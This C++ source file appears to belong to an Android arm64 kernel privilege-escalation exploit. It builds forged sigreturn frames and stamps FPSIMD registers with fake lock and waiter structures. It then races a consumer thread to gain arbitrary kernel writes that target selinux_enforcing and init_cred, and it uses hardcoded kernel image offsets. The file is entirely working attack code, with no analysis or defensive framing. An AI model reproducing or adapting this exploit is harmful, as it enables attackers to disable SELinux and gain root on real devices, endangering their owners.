

#include "common.h"
#include "kernel/target.h"
#include "memory/payload_builder.h"
#include "profile/model.h"
#include "route/route_status.h"

#if !defined(__ANDROID__)

namespace lsprivilege::route {
    RouteStatus do_sigreturn_fake_lock_route(const memory::WriteRequest *) {
        return RouteStatus{.code = ROUTE_UNSUPPORTED};
    }

    bool install_sigreturn_handler() noexcept {
        return false;
    }

    bool probe_sigreturn_handler() noexcept {
        return false;
    }
}
#else

#include <ucontext.h>

using namespace lsprivilege;

namespace {

    constexpr uint32_t kFpsimdMagic = 0x46508001U;
    constexpr uint32_t kFpsimdMinSize = 0x210U;
    constexpr uint32_t kFpsimdVregsBytes = 32U * 16U;

    struct k_fpsimd_context {
        uint32_t magic;
        uint32_t size;
        uint32_t fpsr;
        uint32_t fpcr;
        uint8_t vregs[kFpsimdVregsBytes];
    };

    struct SigreturnStampState {
        std::atomic<uint64_t> tree_pc{0};
        std::atomic<uint64_t> tree_right{0};
        std::atomic<uint64_t> tree_left{0};
        std::atomic<uint64_t> task{0};
        std::atomic<uint64_t> lock{0};
        std::atomic<uint32_t> vregs_off{0};
        std::atomic<uint32_t> stamp_len{0};
        std::atomic<uint32_t> task_word_off{0};
        std::atomic<uint32_t> lock_word_off{0};
        std::atomic<int32_t> status{0};
        std::atomic<int32_t> done{0};
        std::atomic<int32_t> installed{0};
        std::atomic<int32_t> pid{0};
        std::atomic<int32_t> lock_slot{0};

        void reset() noexcept {
            tree_pc.store(0, std::memory_order_relaxed);
            tree_right.store(0, std::memory_order_relaxed);
            tree_left.store(0, std::memory_order_relaxed);
            task.store(0, std::memory_order_relaxed);
            lock.store(0, std::memory_order_relaxed);
            vregs_off.store(0, std::memory_order_relaxed);
            stamp_len.store(0, std::memory_order_relaxed);
            task_word_off.store(0, std::memory_order_relaxed);
            lock_word_off.store(0, std::memory_order_relaxed);
            status.store(0, std::memory_order_relaxed);
            done.store(0, std::memory_order_relaxed);
        }
    };

    SigreturnStampState g_sigreturn_stamp;

    SigreturnStampState &stamp_state() noexcept {
        return g_sigreturn_stamp;
    }

    k_fpsimd_context *find_fpsimd(unsigned char *p, unsigned char *end) noexcept {
        while (static_cast<size_t>(end - p) >= 8U) {
            uint32_t magic = 0;
            uint32_t size = 0;
            memcpy(&magic, p, sizeof(magic));
            memcpy(&size, p + 4, sizeof(size));
            if (magic == 0U && size == 0U) return nullptr;
            if (size < 8U || (size & 15U) != 0U ||
                static_cast<size_t>(end - p) < size) {
                return nullptr;
            }
            if (magic == kFpsimdMagic && size >= kFpsimdMinSize) {
                return reinterpret_cast<k_fpsimd_context *>(p);
            }
            p += size;
        }
        return nullptr;
    }

    void sigreturn_handler(int, siginfo_t *, void *opaque) noexcept {
        auto &state = stamp_state();
        state.status.store(-1, std::memory_order_relaxed);
        auto *uc = static_cast<ucontext_t *>(opaque);
        unsigned char *start = uc->uc_mcontext.__reserved;
        k_fpsimd_context *fp =
                find_fpsimd(start, start + sizeof(uc->uc_mcontext.__reserved));
        const uint32_t vregs_off = state.vregs_off.load(std::memory_order_relaxed);
        const uint32_t stamp_len = state.stamp_len.load(std::memory_order_relaxed);
        if (!fp || vregs_off > kFpsimdVregsBytes ||
            stamp_len > kFpsimdVregsBytes - vregs_off) {
            state.done.store(1, std::memory_order_release);
            return;
        }
        const bool ok = memory::encode_sigreturn_waiter(
            {reinterpret_cast<std::byte *>(fp->vregs + vregs_off), stamp_len},
            static_cast<uintptr_t>(state.tree_pc.load(std::memory_order_relaxed)),
            static_cast<uintptr_t>(state.tree_right.load(std::memory_order_relaxed)),
            static_cast<uintptr_t>(state.tree_left.load(std::memory_order_relaxed)),
            static_cast<uintptr_t>(state.task.load(std::memory_order_relaxed)),
            static_cast<uintptr_t>(state.lock.load(std::memory_order_relaxed)),
            state.task_word_off.load(std::memory_order_relaxed),
            state.lock_word_off.load(std::memory_order_relaxed));
        state.status.store(ok ? 1 : -2, std::memory_order_relaxed);
        state.done.store(1, std::memory_order_release);
    }

    bool install_handler() noexcept {
        struct sigaction action {};
        action.sa_sigaction = sigreturn_handler;
        action.sa_flags = SA_SIGINFO | SA_RESTART;
        sigemptyset(&action.sa_mask);
        return sigaction(SIGUSR2, &action, nullptr) == 0;
    }

    bool stamp_waiter(uintptr_t tree_pc, uintptr_t tree_right,
                      uintptr_t tree_left) noexcept {
        auto &state = stamp_state();

        if (state.installed.load(std::memory_order_acquire) == 0) {
            state.status.store(-3, std::memory_order_relaxed);
            return false;
        }

        const int32_t pid = state.pid.load(std::memory_order_relaxed);
        const int32_t tid = session::g_exploit_session.race.waiter_tid.load(
            std::memory_order_relaxed);
        if (pid <= 0 || tid <= 0) {
            state.status.store(-4, std::memory_order_relaxed);
            return false;
        }
        state.tree_pc.store(tree_pc, std::memory_order_relaxed);
        state.tree_right.store(tree_right, std::memory_order_relaxed);
        state.tree_left.store(tree_left, std::memory_order_relaxed);
        state.status.store(0, std::memory_order_relaxed);
        state.done.store(0, std::memory_order_relaxed);
        if (syscall(SYS_tgkill, pid, tid, SIGUSR2) != 0) return false;
        for (int32_t spin = 0;
             spin < 1000000 && state.done.load(std::memory_order_acquire) == 0;
             spin++) {
            __asm__ volatile("yield" ::: "memory");
        }
        return state.done.load(std::memory_order_acquire) != 0 &&
               state.status.load(std::memory_order_relaxed) == 1;
    }

    int32_t trigger_consumer(int32_t nice_offset) noexcept {
        auto &race = session::g_exploit_session.race;
        race.consumer_calls.store(0);
        race.consumer_success.store(0);
        race.consumer_stop.store(0);
        race.route_delay_usec.store(0);
        race.consumer_nice_offset.store(nice_offset);
        int32_t seq = race.consumer_seq.fetch_add(1, std::memory_order_relaxed) + 1;
        if (seq <= 0) seq = 1;
        race.consumer_go.store(seq);
        for (int32_t spin = 0;
             spin < 100000000 && race.consumer_calls.load() == 0; spin++) {
            __asm__ volatile("yield" ::: "memory");
        }
        race.consumer_go.store(0);

        for (int32_t settle = 0;
             settle < 2000 && race.consumer_inflight.load() == 0; settle++) {
            __asm__ volatile("yield" ::: "memory");
        }
        while (race.consumer_inflight.load()) {
            __asm__ volatile("yield" ::: "memory");
        }
        race.consumer_nice_offset.store(0);
        return race.consumer_calls.load();
    }
}

namespace lsprivilege::route {
    bool install_sigreturn_handler() noexcept {

        sigset_t unblock {};
        sigemptyset(&unblock);
        sigaddset(&unblock, SIGUSR2);
        (void) pthread_sigmask(SIG_UNBLOCK, &unblock, nullptr);
        if (!install_handler()) return false;

        struct sigaction current {};
        if (sigaction(SIGUSR2, nullptr, &current) != 0) return false;
        if (current.sa_sigaction != sigreturn_handler ||
            (current.sa_flags & SA_SIGINFO) == 0) {
            return false;
        }
        stamp_state().installed.store(1, std::memory_order_release);
        stamp_state().pid.store(static_cast<int32_t>(getpid()),
                                std::memory_order_relaxed);
        return true;
    }

    bool probe_sigreturn_handler() noexcept {
        auto &state = stamp_state();
        if (state.installed.load(std::memory_order_acquire) == 0) return false;

        state.vregs_off.store(0, std::memory_order_relaxed);
        state.stamp_len.store(0, std::memory_order_relaxed);
        state.status.store(0, std::memory_order_relaxed);
        state.done.store(0, std::memory_order_relaxed);
        const int32_t pid = state.pid.load(std::memory_order_relaxed);
        const int32_t tid = static_cast<int32_t>(syscall(SYS_gettid));
        if (pid <= 0 || tid <= 0) return false;
        if (syscall(SYS_tgkill, pid, tid, SIGUSR2) != 0) return false;
        for (int32_t spin = 0;
             spin < 1000000 && state.done.load(std::memory_order_acquire) == 0;
             spin++) {
            __asm__ volatile("yield" ::: "memory");
        }
        return state.done.load(std::memory_order_acquire) != 0;
    }

    RouteStatus do_sigreturn_fake_lock_route(const memory::WriteRequest *request) {
        RouteStatus status = {.code = ROUTE_RETRYABLE};
        profile::SigreturnWaiterLayout layout =
                session::g_exploit_session.profile.sigreturn_waiter_layout();

        if (!layout.vregs_off || !layout.stamp_len || !layout.task_word_off ||
            !layout.lock_word_off) {
            status.step = 70;
            status.error_number = EINVAL;
            status.userspace_clean = 1;
            status.kernel_disarmed = 1;
            status.code = ROUTE_FALLBACK_SAFE;
            pr_warning("sigreturn geometry incomplete\n");
            return status;
        }
        const uint32_t vregs_off = *layout.vregs_off;
        const uint32_t stamp_len = *layout.stamp_len;
        const uint32_t task_word_off = *layout.task_word_off;
        const uint32_t lock_word_off = *layout.lock_word_off;
        if (!request || stamp_len < 0x40U || vregs_off > kFpsimdVregsBytes ||
            stamp_len > kFpsimdVregsBytes - vregs_off ||
            (task_word_off & 7U) != 0U || (lock_word_off & 7U) != 0U ||
            task_word_off > stamp_len - 8U || lock_word_off > stamp_len - 8U) {
            status.step = 71;
            status.error_number = EOVERFLOW;
            status.userspace_clean = 1;
            status.kernel_disarmed = 1;
            status.code = ROUTE_FALLBACK_SAFE;
            pr_warning("sigreturn geometry rejected vregs=%u len=%u task=%u lock=%u\n",
                       vregs_off, stamp_len, task_word_off, lock_word_off);
            return status;
        }

        constexpr uintptr_t kGhostRegionImageOff = 0x22E6CE8ULL;

        constexpr uintptr_t kFakeLockBaseOff = 0x100ULL;
        constexpr uintptr_t kFakeLockStride = 0x40ULL;
        constexpr int32_t kFakeLockSlots = 60;

        constexpr uintptr_t kCredUnusedImageOff = 0x0221FC00ULL;
        auto &state = stamp_state();

        const uintptr_t ghost_region = kernel::KIMAGE_TEXT_BASE + kGhostRegionImageOff;
        if (!ghost_region) {
            status.step = 72;
            status.error_number = EINVAL;
            status.userspace_clean = 1;
            status.kernel_disarmed = 1;
            status.code = ROUTE_FALLBACK_SAFE;
            pr_warning("sigreturn ghost region unavailable\n");
            return status;
        }
        const int32_t lock_slot =
                state.lock_slot.fetch_add(1, std::memory_order_relaxed) % kFakeLockSlots;
        const uintptr_t fake_lock =
                ghost_region + kFakeLockBaseOff +
                static_cast<uintptr_t>(lock_slot) * kFakeLockStride;
        const uintptr_t waiter_task = profile::init_task();
        if (!waiter_task) {
            status.step = 73;
            status.error_number = EINVAL;
            status.userspace_clean = 1;
            status.kernel_disarmed = 1;
            status.code = ROUTE_FALLBACK_SAFE;
            pr_warning("sigreturn init_task image unavailable\n");
            return status;
        }

        uintptr_t tree_pc = 0;
        uintptr_t tree_right = 0;
        uintptr_t tree_left = 0;
        const uintptr_t w1_target =
                session::g_exploit_session.addresses.data_alias(
                    profile::selinux_enforcing());
        const bool is_w1 = w1_target && request->target == w1_target;
        if (is_w1) {

            const uintptr_t image_target = profile::selinux_enforcing();
            if (!image_target) {
                status.step = 77;
                status.error_number = EINVAL;
                status.userspace_clean = 1;
                status.kernel_disarmed = 1;
                status.code = ROUTE_FALLBACK_SAFE;
                pr_warning("sigreturn W1 image target unavailable\n");
                return status;
            }
            tree_pc = kernel::KIMAGE_TEXT_BASE + kCredUnusedImageOff;
            tree_right = 0;
            tree_left = image_target;
        } else if (request->preserve_child) {
            uintptr_t value = session::g_exploit_session.heap.current.fake_right;
            if (request->mode == memory::WriteMode::Credential) {
                value = session::g_exploit_session.addresses.init_cred_image_addr();
            }
            if (!value) {
                status.step = 74;
                status.error_number = EINVAL;
                status.userspace_clean = 1;
                status.kernel_disarmed = 1;
                status.code = ROUTE_FALLBACK_SAFE;
                pr_warning("sigreturn write value unavailable mode=%d\n",
                           static_cast<int32_t>(request->mode));
                return status;
            }
            tree_pc = value;
            tree_left = request->target;
        } else {

            const uintptr_t image_cred =
                    session::g_exploit_session.addresses.init_cred_image_addr();
            const uintptr_t repair_alias =
                    session::g_exploit_session.addresses.data_alias(image_cred) + 8;
            uintptr_t leaf_target = request->target;
            if (image_cred && request->target == repair_alias) {
                leaf_target = image_cred + 8;
            }
            tree_pc = leaf_target - 8;
        }

        state.reset();

        state.task.store(waiter_task, std::memory_order_relaxed);
        state.lock.store(fake_lock, std::memory_order_relaxed);
        state.vregs_off.store(vregs_off, std::memory_order_relaxed);
        state.stamp_len.store(stamp_len, std::memory_order_relaxed);
        state.task_word_off.store(task_word_off, std::memory_order_relaxed);
        state.lock_word_off.store(lock_word_off, std::memory_order_relaxed);

        support::checkpoint('b');
        support::touch_fpu();
        (void) syscall(SYS_sched_yield);
        support::touch_fpu();

        const bool stamped = stamp_waiter(tree_pc, tree_right, tree_left);
        int32_t calls = 0;
        if (stamped) {

            calls = trigger_consumer(1);
        }
        support::checkpoint('c');
        if (!stamped) {
            status.step = 75;
            status.error_number = EFAULT;
            status.userspace_clean = 1;
            status.kernel_disarmed = 1;
            status.code = ROUTE_FALLBACK_SAFE;
            pr_warning("sigreturn stamp failed status=%d\n",
                       state.status.load(std::memory_order_relaxed));
            return status;
        }

        status.userspace_clean = 1;
        status.kernel_disarmed = 1;
        if (calls > 0) {
            status.step = 0;
            status.error_number = 0;
            status.code = ROUTE_OK;
        } else {
            status.step = 76;
            status.error_number = ETIMEDOUT;
            status.code = ROUTE_FALLBACK_SAFE;
        }
        pr_info("sigreturn route status=%d target=0x%016zx vregs=0x%x calls=%d "
                "slot=%d pc=0x%016zx right=0x%016zx left=0x%016zx "
                "task=0x%016zx lock=0x%016zx\n",
                status.code, request->target, vregs_off, calls, lock_slot,
                tree_pc, tree_right, tree_left, waiter_task, fake_lock);
        state.reset();
        return status;
    }
}

#include "race/threads.hpp"
#include "route/route_policy.hpp"

namespace lsprivilege::route {

    bool SigreturnWaiterPolicy::w2_fast_repair_prebuild(
        session::ExploitSession &exploit_session) noexcept {
        const memory::WriteRequest repair_request = memory::WriteRequest::make(
            exploit_session.addresses.data_alias(
                exploit_session.addresses.init_cred_image_addr()) + 8,
            memory::WriteMode::Zero, 1);
        (exploit_session.heap.current.base) =
                support::prepare_good_kernel_page(repair_request);
        if (!(exploit_session.heap.current.base) || !support::stash_prebuilt_page()) {
            pr_warning("sigreturn W2 fast repair prebuild failed\n");
            support::discard_prebuilt_page();
            return false;
        }
        pr_info("sigreturn W2 fast repair payload prebuilt\n");
        return true;
    }

    bool SigreturnWaiterPolicy::w2_fast_repair_activate(
        session::ExploitSession &exploit_session) noexcept {
        if (!support::activate_prebuilt_page()) {
            pr_warning("sigreturn W2 fast repair activation failed\n");
            return false;
        }
        const memory::WriteRequest repair_request = memory::WriteRequest::make(
            exploit_session.addresses.data_alias(
                exploit_session.addresses.init_cred_image_addr()) + 8,
            memory::WriteMode::Zero, 1);
        pr_info("sigreturn W2b: firing prebuilt init_cred+8 repair\n");
        exploit_session.race.fast_repair.store(1);
        const Status repaired = race::run_main_route_threads(repair_request);
        exploit_session.race.fast_repair.store(0);
        if (!repaired) {
            pr_warning("sigreturn W2 fast repair route failed\n");
            return false;
        }
        return true;
    }
}

#endif
